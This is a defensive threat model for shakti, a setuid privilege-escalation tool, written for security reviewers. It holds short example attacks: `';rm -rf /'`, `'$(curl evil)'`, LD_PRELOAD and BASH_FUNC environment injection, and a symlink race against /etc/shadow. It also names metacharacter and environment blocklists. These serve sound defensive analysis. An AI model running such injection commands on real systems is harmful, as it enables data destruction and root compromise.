# Shakti Threat Model

Structured for an external security reviewer. Pairs with
[`overview.md`](overview.md) (security model + auth flow) and the
ADRs under [`docs/adr/`](../adr/).

## Scope

Shakti is a setuid-root (or CAP_SETUID/CAP_SETGID-granted) privilege
escalation tool. It accepts a command from an unprivileged caller,
authorises it against a TOML policy, authenticates the caller, and
execs the command as a target user (typically root).

This document covers shakti 0.7.x (cyrius port). Most of the T1–T14
vectors below were written against the core auth/policy/exec surface; the newer
exec-path features — capability drop (ADR-007), session-logging PTY relay
(ADR-008), SELinux/AppArmor exec contexts (ADR-009), and the opt-in NSS
group backend (ADR-010, T12) — are reviewed in
[`../audit/2026-06-02-internal-review.md`](../audit/2026-06-02-internal-review.md)
and had a dedicated CVE/0-day pass in 0.7.0
([`../audit/2026-06-16-0.7.0-cve-audit.md`](../audit/2026-06-16-0.7.0-cve-audit.md)).
The Rust 0.1.x line is
preserved in `rust-old/` for reference and is not in scope.

## Attacker classes

### A1 — Local unprivileged user (primary)

Has a login shell or exec path on the system with a real UID > 0. Can
read world-readable files, modify their own home, and invoke shakti.
Cannot modify root-owned filesystem objects.

**Goal**: execute arbitrary code as root, or as a user whose policy
they are not permitted to assume.

### A2 — Compromised authorised user

A local user who has a legitimate policy entry granting them a
specific allowed command set. Has ever-typed their correct password
at shakti's prompt in the current session (so may have a valid
timestamp cache).

**Goal**: escape their policy's command set, or extend access beyond
their TTY / timestamp TTL.

### A3 — Co-located unprivileged process

Runs under the same real UID as A1 but through a different entry
point (e.g. a compromised network daemon). Can inspect the user's
process table, `/proc/<pid>/*`, attach ptrace before shakti calls
`setuid`.

**Goal**: intercept shakti's authentication material, or corrupt its
runtime state before privilege drop.

### A4 — Filesystem-level attacker (shared-writable paths)

Controls a world-writable directory shakti touches — typically `/tmp`
under a malicious user's symlink-race scenario. Cannot write to
`/etc`, `/var/run/agnos/sudo/`, or other root-owned paths.

**Goal**: coerce shakti into writing to a root-owned file of the
attacker's choosing via a TOCTOU race.

### A5 — Hostile policy author

A root-equivalent actor who wrote the policy file. Out of scope in
the traditional sense (they're already root), but the linter
(`--check`) actively helps this class write safer policy; see
[ADR-003](../adr/003-argument-level-command-matching.md) and the
policy linter output in `src/policy.cyr:lint_policy`.

### Out of scope

- **A6 — Kernel-level attacker**: owns the box. Shakti assumes the
  kernel correctly enforces `setuid`, `setgid`, file permissions,
  and `O_NOFOLLOW` symlink rejection. No mitigations apply.
- **A7 — Physical access**: cold-boot, hardware key logger, bus
  sniffing. Not addressed.
- **A8 — Upstream supply chain**: a compromised cyrius toolchain
  binary could emit a backdoor at compile time. Mitigated externally
  via the compiler's reproducible self-host. shakti's `cyrius.lock`
  pins the hash of every stdlib file and the commit of sakshi, and
  CI checks it; the toolchain itself stays the trust root.

## Trust boundaries

```
Attacker surface  →  [CLI] → [Policy] → [Authz] → [Auth] → [TS] → [Env] → [Exec]  →  Root-privileged child
                      ───────────────── Shakti enforces ──────────────────
```

Each gate is independently enforced. A failure of one must not
silently bypass the others.

| Boundary | What's trusted | What's untrusted |
|---|---|---|
| CLI input | argv byte strings, argv length | content — any byte sequence possible |
| Caller identity | `getuid()` / `getgid()` kernel return | the name in `/etc/passwd` (read-only), but the uid is canonical |
| Policy file | `/etc/agnos/sudoers.toml` root-owned, non-world-writable | content is trusted once ownership/mode pass |
| Fragment dir | `/etc/agnos/sudoers.d/` root-owned, non-world-writable dir; each `.toml` fragment root-owned + non-world-writable | same checks applied to every fragment individually |
| Timestamp file | `/var/run/agnos/sudo/<user>[:<tty>]` root-owned, non-symlink | mtime is trusted iff ownership passes |
| Target child | inherits setuid/setgid identity, sanitised env, closed fds | anything the target does post-exec is the target's responsibility |

## Assumption register

Security of shakti depends on these assumptions. Violation of any
invalidates the corresponding threat-class mitigations.

| # | Assumption | If violated |
|---|---|---|
| S1 | `/etc/passwd` and `/etc/group` are writable only by root | caller identity + target lookup can be forged |
| S2 | `/usr/bin/su`, started by a uid other than 0, behaves canonically: reads password from stdin, runs `-c true`, exits 0 iff password matched. (For uid 0 it asks for nothing, so `su_authenticate` refuses to answer there.) Used only where `unix_chkpwd` is missing or could not be run, which a failed pipe or fork counts as | authentication can succeed with wrong password, or be bypassed entirely |
| S3 | Kernel enforces `setuid(uid)` semantics — if caller wasn't already uid 0, the syscall rejects any uid the process is not permitted to assume | privilege drop could fail silently and leave elevated uid intact |
| S4 | Kernel enforces `O_NOFOLLOW` atomically: the open(2) call rejects symlinks without a stat/open race window | timestamp TOCTOU comes back ([ADR-001](../adr/001-timestamp-o-nofollow.md)) |
| S5 | `close_range(3, -1, 0)` is available (Linux ≥ 5.9) | fd sanitisation silently no-ops; inherited fds leak to target |
| S6 | No other setuid binary in the caller's PATH can be coerced into writing to `/var/run/agnos/sudo/` | timestamp can be forged by a sibling setuid tool |
| S7 | The policy file's `include_dir` (if set) points at a root-owned, non-world-writable directory | unprivileged fragment injection |
| S8 | CLOCK_REALTIME is monotonic enough that an attacker with root can't already have set the clock backward to extend a timestamp TTL | timestamp TTL check becomes meaningless |
| S9 | Cyrius toolchain produces correct setuid-safe code (no use-after-free, no uninitialised memory leak to child) | lower-level corruption of any surface above |
| S10 | Target user's `/etc/passwd` home and shell are correct | `SUDO_USER` / `HOME` / `SHELL` env may be wrong, but this is informational only — security doesn't depend on it |

## Threats and mitigations

### T1 — Shell injection via command name (A1)

**Attack**: pass `shakti ';rm -rf /'` or `shakti '$(curl evil)'`.

**Mitigation**: `validate_command` in `src/validate.cyr` rejects
`; | & ` $ ( ) { } < > !` in argv[0] before it reaches policy or
exec. `_has_shell_meta` covers all 12 shell metacharacters. Command
args are passed as separate argv entries to `execve` — never
concatenated into a shell string.

**Residual risk**: if a consumer of the library passes argv to a
shell wrapper (bash `-c`, sh `-c`), it re-introduces injection.
Consumer guide explicitly warns against this; shakti's own exec path
is shell-free.

**Test coverage**: `validate.tcyr:t_validate_rejects_metachars`,
`fuzz.tcyr:fuzz_validate_command` (2500 iters with adversarial byte
menu including all 12 metachars).

### T2 — Environment-variable injection (A1)

**Attack**: `LD_PRELOAD=/tmp/evil.so shakti mycmd` or
`BASH_FUNC_cd%%=()$(malicious) shakti bash`.

**Mitigation**: three layers in `src/env.cyr` — prefix blocking of
`LD_*` and `BASH_FUNC_*` (ShellShock), explicit blocklist of 54
shell/locale/interpreter names, allow-list default. See
[ADR-004](../adr/004-env-sanitization-strategy.md).

Implementation uses cyrius's `lib/hashmap` (O(1) lookup per env
var). Hot path benchmark: 33 µs per `sanitize_environment` call
across a typical env size of ~30 vars.

**Residual risk**: a new interpreter language ships with a dangerous
env var the blocklist doesn't know about. Mitigated by the
allow-list default — only `TERM`, `LANG`, `TZ`, `DISPLAY`,
`XAUTHORITY`, etc. pass through unless policy `env_keep` opts in.

**Test coverage**: `env.tcyr` (80 assertions, and one more for each safe
variable set where it runs; includes `LD_FUTURE_EXPLOIT` as a forward-compat
check + `BASH_FUNC_*` catch-all).

### T3 — Timestamp file tampering (A4 symlink race, A3 ptrace)

**Attack**: create a symlink at `/var/run/agnos/sudo/<user>` pointing
at `/etc/shadow` between shakti's stat and write; shakti writes a
zero-length file over shadow under root.

**Mitigation**: `update_timestamp` uses
`O_NOFOLLOW | O_CREAT | O_TRUNC | O_WRONLY` in a single `open()`
call. Kernel atomically rejects the symlink — no check-then-write
window. Directory itself is verified root-owned and
non-world-writable at `_shk_ensure_ts_dir`. Per-TTY isolation means
a stolen timestamp only grants access within one session.

See [ADR-001](../adr/001-timestamp-o-nofollow.md).

**Residual risk**: S4 (kernel enforcement of `O_NOFOLLOW`). No
application-level mitigation possible.

**Test coverage**: `timestamp.tcyr:t_reject_symlink`,
`fragments.tcyr:t_fragments_world_writable_dir`.

### T4 — Authorization bypass via command-arg elision (A1)

**Attack**: policy forbids `deny_commands = ["/usr/bin/systemctl stop firewall"]`,
attacker runs `shakti -- /usr/bin/systemctl stop firewall`. Authz
receives only the binary path; deny rule never matches.

**Mitigation**: `check_authorization` receives the **full command
string including arguments**. `command_matches` has an explicit
trailing-` *` wildcard and falls back to path-only matching only for
directory-glob and basename patterns where argument comparison
doesn't apply. See [ADR-003](../adr/003-argument-level-command-matching.md).

**Test coverage**: `policy.tcyr:t_authz_deny_precedence_over_all`,
`policy.tcyr:t_authz_deploy_denied`,
`fuzz.tcyr:fuzz_command_matches` (2500 iters × boolean-return
invariant check).

### T5 — Path traversal in usernames (A1)

**Attack**: `shakti -u '../etc/passwd'` attempts to make the
timestamp path resolve outside the directory.

**Mitigation**: `validate_username` in `src/validate.cyr` rejects
empty, `.`, `..`, any string containing `/`, and any null byte
before it reaches filesystem layers. `validate_username` is called
at both `update_timestamp` and `invalidate_timestamp` entry.

**Test coverage**: `validate.tcyr:t_username_path_traversal`,
`fuzz.tcyr:fuzz_validate_username` (2500 iters × property: "if
returns OK, the string has no `/`, is not `.`, is not `..`").

### T6 — Password exposure in memory (A3 ptrace, A6 kernel leak)

**Attack**: attach ptrace to shakti during authentication, scan its
heap, extract the plaintext password.

**Mitigation**: `_prompt_and_authenticate` declares
`secret var pbuf[1024]` (cyrius v5.3.5). The compiler synthesises a
zeroise prologue wired into every return path — successful auth,
MAX_AUTH_ATTEMPTS exhaustion, empty input, any exception. Between
attempts, an explicit `memset(&pbuf, 0, PW_BUF_CAP)` clears residue
for the in-loop window. The password never survives past
`_prompt_and_authenticate`'s return.

Terminal echo is disabled via `TCSETS` with `ECHO` cleared before
prompting, restored regardless of subsequent outcome.

Signals `SIGINT`, `SIGQUIT`, `SIGTSTP` are masked during the auth
window so Ctrl-C can't leave a partial state.

**Residual risk**: the kernel pipe buffer holding the password en
route to `unix_chkpwd` (or, where that cannot be run, `su`) is not under
shakti's control. The helper reads from fd 0 once and proceeds; until
then the password is in the pipe buffer. Mitigated by the short window
and the helper's canonical behaviour (S2 for `su`).

**Test coverage**: absence of a crash in `auth.tcyr`; the zeroise is
an emit-level guarantee (cyrius v5.3.5 tests this generically).

### T7 — Fd leak to target process (A2)

**Attack**: open a sensitive fd in the caller (e.g. open
`/dev/kmem` or inherit a socket via systemd) before invoking shakti;
the target inherits it.

**Mitigation**: `syscall(SYS_CLOSE_RANGE, 3, -1, 0)` closes every fd
above stderr before `execve`. Error ignored — on kernels < 5.9 the
syscall returns -ENOSYS and fds stay open (see S5).

**Residual risk**: S5. Old kernels. For a modern AGNOS install this
is non-issue; for legacy deployments, document required kernel
version.

### T8 — Policy file replacement (A1 if /etc is world-writable; A5 if policy author is hostile)

**Attack**: replace `/etc/agnos/sudoers.toml` with a permissive
policy that grants the attacker `ALL` commands.

**Mitigation**: `load_policy` stats the file first — rejects if
`uid != 0` or mode has the world-writable bit set. The checks follow
symlinks, so they apply to the file a link points at. Same
gates apply to every `include_dir` fragment. See
[dependency-watch.md](../development/dependency-watch.md) assumption
S1 + S7.

**Choosing another policy** (A1). Until 0.7.4 any caller could pass `-p` with
any root-owned file, and its rules ran commands as root: an old backup or an
installed example was enough. `-p` is now refused unless the real uid is 0,
before any mode reads a policy and with no fall back to the installed one. A
relative `include_dir` is refused as well, because it was looked up from the
caller's working directory. The default path is a constant and no environment
variable is read for it. A library consumer picks its own path
(`cfg_set_policy_path`) and must not take it from an untrusted caller.
Tested with a setuid binary in `tests/integration/policy_load.sh`.

**A mistake in the file** (A5 without the hostility) refuses the policy
when shakti cannot read it as written: an unknown key or section, a value of
the wrong type, an unclosed string or list, a stray line. Each used to be
skipped or read as empty, which widens a rule. `fuzz.tcyr` changes every
structural byte of a rule to every other value and checks that none of the
results allows more.

**Residual risk**: a mistake that is still valid. A key given twice in one
rule keeps the last value, so a second `deny_commands` line replaces the
first. A wrong path or name inside the quotes cannot be told from a right
one; `shakti -c` and review are what there is. Group-writable files are
accepted, and a fragment that fails its ownership or mode check is skipped
without a word.

**Disclosure through the error text.** The reason for a refusal quotes the
policy, which may be readable by root only. So `src/main.cyr` prints it only
when the real uid is 0.

### T9 — TTY hijack / timestamp reuse (A2, A3)

**Attack**: read another user's timestamp file; use their
authenticated session to run commands.

**Mitigation**: per-TTY isolation. `timestamp_path(user)` produces
`/var/run/agnos/sudo/<user>:<tty>` (sanitised from
`/dev/pts/<N>`-style paths). A user authenticated on `pts/3` cannot
use a timestamp from `pts/7`. If the caller has no TTY, the path is
`/var/run/agnos/sudo/<user>` with no TTY suffix — still root-owned
and uid-scoped.

TTL is configurable per-policy (`timestamp_ttl` in `[defaults]`);
default 300 seconds.

**Residual risk**: A3 can ptrace a shakti process mid-session and
extract the already-validated state. Mitigation: the uid drop
happens early; anything post-drop runs as the target user, not as
root. An attacker who can ptrace a target-uid process has already
won the target-uid battle.

### T10 — Co-located setuid binary that writes to timestamp dir (A1 + assumption S6 violation)

**Attack**: another setuid binary on the system accepts a path
argument and writes to it. Attacker uses it to create a root-owned
timestamp file.

**Mitigation**: none at the shakti layer. This is assumption S6 —
system-level hardening (remove unnecessary setuid bits, audit all
setuid binaries). Part of AGNOS's broader minimum-setuid policy,
not shakti's responsibility.

### T11 — TIOCSTI terminal-input injection (A2, lateral uid move)

**Attack**: `shakti -u otheruser /bin/cmd` invokes the target as
`otheruser` while inheriting the caller's tty. If `otheruser` is
hostile, they can use the `TIOCSTI` ioctl against the shared tty
(which they now have an open fd to, via inherited stdin) to inject
synthetic keystrokes back into the caller's shell after shakti exits.
Same class as OpenDoas CVE-2023-28339 and util-linux runuser
CVE-2016-2779.

**Mitigation today**: partial. Shakti does not currently allocate
a new PTY for the target process. The caller-to-target uid
direction (typical invocation: caller → root) is less severely
exposed than the root→caller direction because the target is the
elevated side; but lateral uid moves (developer → service-account)
are real usage and do expose this.

**Residual risk**:
1. On Linux ≥ 6.2, operators can disable `TIOCSTI` system-wide via
   the `legacy_tiocsti` sysctl or `LEGACY_TIOCSTI` build option.
   Document this in the operations guide; rely on it as a kernel-
   level backstop.
2. **Shipped (0.5.1, ADR-008):** when a rule sets `log_session`, shakti
   allocates a per-invocation PTY and relays I/O, which naturally
   defeats TIOCSTI injection — the target runs on a fresh slave and the
   parent holds the master, never a writable fd against the caller's
   original tty.
3. **Shipped (0.7.0, ADR-011):** the PTY path is now also taken — with no
   transcript — for a **lateral uid move** (target is neither the caller
   nor root), the direction this attack actually exploits
   (`developer → service-account`). `session_needs_pty` gates it; a hostile
   lateral target therefore never holds a writable fd to the caller's tty.
   The remaining direct-exec cases are `caller → root` and same-uid, where
   TIOCSTI back-injection is not a privilege gain (root could act directly;
   same-uid is already the caller). Residual-risk #1 (the `legacy_tiocsti`
   sysctl, default-restricted on Linux ≥ 6.2) backstops `caller → root`.
   **Unconditional PTY** (covering even `caller → root`, full `sudo
   use_pty` parity) is on the roadmap behind its own ADR.

**Test coverage**: none today (the CVE class has no unit-testable
equivalent without pty setup). Absence-of-mitigation documented in
[`audit/2026-04-20-external-cve-review.md`](../audit/2026-04-20-external-cve-review.md)
OpenDoas CVE-2023-28339 row.

### T12 — Opt-in NSS root foreign-call path (A2, code-exec as root)

**Attack**: with `nss_groups` enabled (ADR-010), shakti `dlopen`s
`libc.so.6` — and transitively NSS modules (`nss_ldap`, `nss_sss`) — **as
root**, via the cyrius `fdlopen` helper. Two sub-vectors: (a) a
caller-replaceable helper binary would be `execve`'d as root before
authentication (the original setuid-`fdlopen` hazard); (b) a hostile or
trojaned NSS module / `nsswitch.conf` could run code in shakti's root
context. This is the same trust model `sudo` operates under when it does
NSS lookups.

**Mitigation today**: strong, and **off by default**.
1. The path is gated behind the opt-in `[defaults] nss_groups` flag — a
   default install never reaches it (T12 simply does not exist there).
2. shakti calls `fdlopen_init_trusted` **only**: the helper is resolved at
   the root-owned `/usr/lib/cyrius/dlopen-helper` and `lstat`-verified
   (regular file, uid 0, not a symlink, not group/other-writable); the
   caller's `$HOME` copy is never a candidate. Sub-vector (a) is closed by
   construction — see ADR-010 and the archived cyrius proposal.
3. The environment is already sanitised (ADR-004) before the bootstrap, so
   NSS/resolver env-var influence is removed.
4. Bootstrap failure fails closed to the `/etc/group` files parser
   (fail-safe: files can only shrink the group set), and the
   backend-selection outcome is audit-logged (`NSS_BACKEND`).

**Residual risk**: sub-vector (b) — trust in the host's installed NSS
modules and `nsswitch.conf` — is inherent to honouring NSS at all and is
identical to `sudo`'s exposure. An operator who enables `nss_groups`
accepts that they trust their own NSS configuration. `getpwnam_r`
(passwd-side NSS) is deliberately *not* wired yet, keeping the foreign-call
surface to the two group symbols.

**Test coverage**: toggle + fail-safe fallback unit-tested
(`identity.tcyr` — `nss group backend toggle + fail-safe fallback`); the
live libc path requires the helper + an NSS source and is an integration
concern.

### T13 — An ignored SIGCHLD hides how a child ended (A1)

**Attack**: ignore SIGCHLD and start shakti. The disposition survives
`execve`, setuid included, and under it the kernel reaps shakti's children
itself: `waitpid` fails, and a caller that does not look reads whatever was
in its status word.

**Mitigation**: `shk_run` sets SIGCHLD back to its default before anything
else, so neither shakti nor the command it runs keeps the caller's choice.
Behind it, every `waitpid` in the CLI and in the library's `su` fallback
requires the child's own pid: a status that nobody saw is a failed
authentication, or exit 1 with a message for a command. `lib/pam.cyr` does
the same for `unix_chkpwd` since cyrius 6.6.20 (CYRIUS-2026-0029).

**History**: with cyrius before 6.6.20 a wrong password could authenticate
this way. In shakti 0.7.3 and 0.7.4 none did, the right one included.
Through 0.7.4 a command on a PTY ended with exit 0 under it, whatever its
own status was.

**Residual risk**: the library leaves the consumer's signal dispositions
alone. A consumer of `authenticate()` that ignores SIGCHLD gets a refusal
for every password.

**Test coverage**: `tests/integration/auth.sh`,
`auth.tcyr:t_unobserved_verdict_is_no_authentication`.

### T14 — A file size limit keeps a command off the record (A1, A2)

**Attack**: set the file size limit to 0, ignore or block SIGXFSZ, and start
shakti. All three survive `execve`, setuid included. The write to
`/var/log/agnos/sudo.log` then fails without a word and the command runs. With
`log_session` the transcript stays empty as well.

**Mitigation**: before anything else `shk_run` lifts the limit, sets SIGXFSZ
back to its default and unblocks it. The command gets the caller's limit back
just before `execve`. Raising a hard limit takes CAP_SYS_RESOURCE, which
setuid-root has and a container may withhold: there SIGXFSZ ends shakti at the
first log write that does not fit, before the command starts. A transcript
whose header cannot be written, whatever the reason, refuses the command.

**History**: through 0.7.4 any caller with a rule could do this.

**Residual risk**:
1. The audit file is otherwise best effort. Where it cannot be written for
   another reason (no directory, a full disk), the command runs, and the line
   on stderr is all there is.
2. Where a hard limit cannot be lifted, one that has room for the audit line
   and the header ends the relay later, and the transcript with it. The caller
   can end the relay with `kill` anyway; see the roadmap, *The record of a
   command*.
3. For a command on a PTY it is shakti that writes to the caller's stdout, so
   the caller's limit does not hold for that output.
4. The library leaves the consumer's limits and signals alone.

**Test coverage**: `tests/integration/audit_log.sh`,
`session.tcyr:t_header_says_it_was_not_written`.

## Non-goals

- **Rate limiting across invocations.** Each shakti invocation gets
  MAX_AUTH_ATTEMPTS (3) password tries, but a scripted attacker can
  spawn a new shakti process per password guess. Rate limiting
  across sessions is a future (v0.3+) consideration — not currently
  blocked, just not scoped.
- **Protection of the target session post-exec.** Once shakti calls
  `execve`, the target process runs with target-uid permissions.
  Anything it does (read secrets, spawn children, open network)
  is the target user's responsibility.
- **Kernel-level confidentiality.** Against A6 no userspace
  mitigation applies.
- **Replay of the full command history (by default).** Audit logs
  always record the authorised command (`src/audit.cyr:audit_log`). Full
  stdin/stdout transcript recording is available per-rule via
  `log_session` / `log_input` (ADR-008, shipped 0.5.1/0.6.2) but is
  off by default.

## Open gaps (tracked)

| Gap | Where tracked | Blocks v1.0? |
|---|---|---|
| ~~LDAP / sssd **group** resolution~~ — **shipped 0.6.4** ([ADR-010](../adr/010-nss-group-dispatch-via-fdlopen.md)), opt-in via `nss_groups`; new vector tracked as T12 | done | No — closed |
| LDAP-only **passwd** (primary GID via `getpwnam_r`) | follow-on to ADR-010; files-based today | No |
| ~~Internal CVE/0-day audit~~ — **done in 0.7.0** ([findings](../audit/2026-06-16-0.7.0-cve-audit.md)) | done | No — closed |
| What a caller can still do to the record of a command | roadmap, *The record of a command* | No |
| Consumer integration (argonaut/agnoshi/daimon) | roadmap 0.9.x + v1.0 Criteria | Yes — consumer-side work |

## Related documents

- [`audit/2026-04-20-external-cve-review.md`](../audit/2026-04-20-external-cve-review.md)
  — maps this threat model's classes against known CVEs in sudo /
  doas / su / PAM / NSS. Every T-entry above has a companion section
  there with the specific CVE references that exemplify the attack
  class. Updated together.
- [`audit/2026-06-16-0.7.0-cve-audit.md`](../audit/2026-06-16-0.7.0-cve-audit.md)
  — the 0.7.0 internal audit. Current truth where it differs from the
  April survey: closes the TIOCSTI Open rows (T11 → mitigated for lateral
  uid moves, ADR-011), fixes the getgrouplist clamp (F-1), re-baselines
  the now-shipped PAM/NSS rows, and adds pwnkit (T12-adjacent; N/A).
- [`overview.md`](overview.md) — architectural view of the same
  surface (modules, auth flow, policy format).

## Review process

This document is updated whenever:

1. A new threat class or attack path is identified.
2. An assumption is added, removed, or reclassified.
3. A mitigation is added, weakened, or removed.
4. An ADR lands that changes the security surface.

Change history lives in git log for this file. External reviewers
should expect this document to be the single structured handoff,
cross-referenced from the ADRs and the `overview.md`.
